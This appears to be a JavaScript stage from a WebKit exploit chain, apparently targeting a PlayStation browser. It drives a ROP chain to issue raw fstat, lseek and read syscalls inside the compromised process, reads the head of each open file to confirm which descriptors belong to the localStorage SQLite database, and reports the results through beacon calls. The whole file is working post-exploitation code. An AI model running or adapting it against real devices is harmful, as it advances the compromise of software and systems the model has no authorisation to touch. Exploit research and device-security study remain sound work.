// fd identity + REG-file content validation — prove which fds are the WebKit
// localStorage SQLite DB (the "+3" that pins firstDup=17), by CONTENT not number.
//
// Prior sweep found 3 regular files (fd5/8/9, consecutive inodes, sizes
// 143360/0/32768 = SQLite main/WAL/SHM). This reads each REG fd's head and
// checks the real signatures so the identification is robust to fd renumbering:
//   - "SQLite format 3\0"          -> main .sqlite3 (fd5)
//   - "ItemTable"/"CREATE TABLE"    -> it's a WebKit localStorage DB specifically
//   - WAL-index magic 0x377f0682/83 -> the -shm file (fd9)
//   - size 0                        -> the checkpointed -wal (fd8)
//
// NON-DESTRUCTIVE: fstat + lseek(0) + read (reads only, no write/ioctl, no kernel
// land). All syscalls via the poc_run ROP chain; parsed in poc_finish.
//   r0: getpid   r1: fstat 0..MAXFD   r2: lseek(0)+read each REG fd

globalThis.POC_ROUNDS = 3;

const SYS_READ = 0x3;
const SYS_FSTAT = 0xbd;
const SYS_LSEEK = 0x1de;

const MAXFD = 24;          // inherited fds live low; localStorage is < 20
const STAT_SIZE = 0x80;
const READ_LEN = 0x1000;   // one SQLite page: holds the header + page-1 schema
const MAX_REG = 6;         // read buffers for up to 6 regular files

const ST_INO = 0x04;
const ST_MODE = 0x08;
const ST_SIZE = 0x48;
const S_IFMT = 0xf000;
const S_IFREG = 0x8000;
const TYPE_NAME = { 0x1000: 'FIFO', 0x2000: 'CHR', 0x4000: 'DIR', 0x8000: 'REG', 0xa000: 'LNK', 0xc000: 'SOCK' };

const fdp = { statOff: [], regs: [], armed: false };

function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}
function fdp_off(addr) {
  return Number(addr - native_context.stage.backing);
}

function poc_run() {
  const R = globalThis.POC_ROUND;

  if (R === 1) {
    const calls = [];
    fdp.statOff = new Array(MAXFD);
    for (let fd = 0; fd < MAXFD; fd++) {
      const buf = malloc(STAT_SIZE);
      for (let k = 0; k < STAT_SIZE; k += 8) stage_view.setFloat64(fdp_off(buf) + k, 0, true);
      fdp.statOff[fd] = fdp_off(buf);
      calls.push(poc_syscall(SYS_FSTAT, [fd, buf])); // slot 1+fd
    }
    fdp.armed = true;
    return calls;
  }

  if (R === 2 && fdp.armed) {
    const prev = globalThis.POC_PREV || [];
    fdp.regs = [];
    const calls = [];
    for (let fd = 0; fd < MAXFD; fd++) {
      const ret = prev[1 + fd] != null ? Number(BigInt.asIntN(64, prev[1 + fd])) : -999;
      if (ret < 0) continue;
      const off = fdp.statOff[fd];
      const mode = stage_view.getUint16(off + ST_MODE, true);
      if ((mode & S_IFMT) !== S_IFREG) continue;
      if (fdp.regs.length >= MAX_REG) break;
      const ino = stage_view.getUint32(off + ST_INO, true) >>> 0;
      const size = stage_view.getUint32(off + ST_SIZE, true) >>> 0;
      const buf = malloc(READ_LEN);
      for (let k = 0; k < READ_LEN; k += 8) stage_view.setFloat64(fdp_off(buf) + k, 0, true);
      fdp.regs.push({ fd, ino, size, rdOff: fdp_off(buf) });
      // lseek(fd,0,SEEK_SET) then read: get the header without disturbing offset net.
      calls.push(poc_syscall(SYS_LSEEK, [fd, 0, 0]));
      calls.push(poc_syscall(SYS_READ, [fd, buf, READ_LEN]));
    }
    // chain: slot0=getpid; per reg r: [lseek@1+r*2, read@1+r*2+1].
    for (let r = 0; r < fdp.regs.length; r++) fdp.regs[r].rdSlot = 1 + r * 2 + 1;
    return calls;
  }

  return [];
}

function fdp_ascii(off, len) {
  let s = '';
  for (let i = 0; i < len; i++) {
    const c = stage_view.getUint8(off + i);
    s += c >= 0x20 && c < 0x7f ? String.fromCharCode(c) : '.';
  }
  return s;
}
function fdp_hex(off, len) {
  let s = '';
  for (let i = 0; i < len; i++) s += stage_view.getUint8(off + i).toString(16).padStart(2, '0');
  return s;
}
// Printable runs >=4 chars matching the strings that identify a localStorage DB.
function fdp_scan_strings(off, len) {
  const hits = [];
  let cur = '';
  const re = /sqlite|ItemTable|CREATE TABLE|manuals|localstorage|playstation|origin/i;
  for (let i = 0; i < len; i++) {
    const c = stage_view.getUint8(off + i);
    if (c >= 0x20 && c < 0x7f) {
      cur += String.fromCharCode(c);
    } else {
      if (cur.length >= 4 && re.test(cur) && hits.indexOf(cur) < 0) hits.push(cur);
      cur = '';
    }
  }
  if (cur.length >= 4 && re.test(cur) && hits.indexOf(cur) < 0) hits.push(cur);
  return hits;
}

function poc_finish() {
  try {
    if (!fdp.armed) { beacon('FDP', 'not armed'); flush_beacons(); return; }
    beacon('FDP', `REG files read = ${fdp.regs.length}`);
    const prev = globalThis.POC_PREV || [];
    let dbFd = -1;
    for (const r of fdp.regs) {
      const n = prev[r.rdSlot] != null ? Number(BigInt.asIntN(64, prev[r.rdSlot])) : -999;
      const o = r.rdOff;
      const magic = fdp_ascii(o, 16);
      const head = fdp_hex(o, 16);
      const isSqlite = magic.indexOf('SQLite format 3') === 0;
      // WAL-index (-shm) magic: 0x377f0682 / 0x377f0683, either endianness.
      const w0 = stage_view.getUint32(o, true) >>> 0;
      const isShm = w0 === 0x377f0682 || w0 === 0x377f0683 || w0 === 0x82067f37 || w0 === 0x83067f37;
      const kind = isSqlite ? 'SQLITE-DB' : isShm ? 'WAL-SHM' : (r.size === 0 ? 'empty(WAL?)' : 'other');
      beacon('REG', `fd=${r.fd} ino=${r.ino} size=${r.size} read=${n} kind=${kind} magic="${magic}" head=${head}`);
      const strs = fdp_scan_strings(o, Math.max(0, Math.min(READ_LEN, n > 0 ? n : 0)));
      if (strs.length) beacon('REGSTR', `fd=${r.fd} [${strs.slice(0, 12).join(' | ').slice(0, 300)}]`);
      if (isSqlite) dbFd = r.fd;
      flush_beacons();
    }
    const regFds = fdp.regs.map((r) => r.fd).join(',');
    beacon('FDP', `localStorage main DB fd=${dbFd}; all REG fds=[${regFds}] (these are the close-at-start set)`);
    beacon('FDP', dbFd >= 0 ? 'CONFIRMED: a REG fd is a SQLite DB — validate REGSTR shows ItemTable/manuals' : 'NOT CONFIRMED: no SQLite magic found — fd theory wrong, do not close');
    flush_beacons();
  } catch (e) {
    beacon('FDP', 'EXC ' + String((e && e.message) || e).slice(0, 110));
    flush_beacons();
  }
}
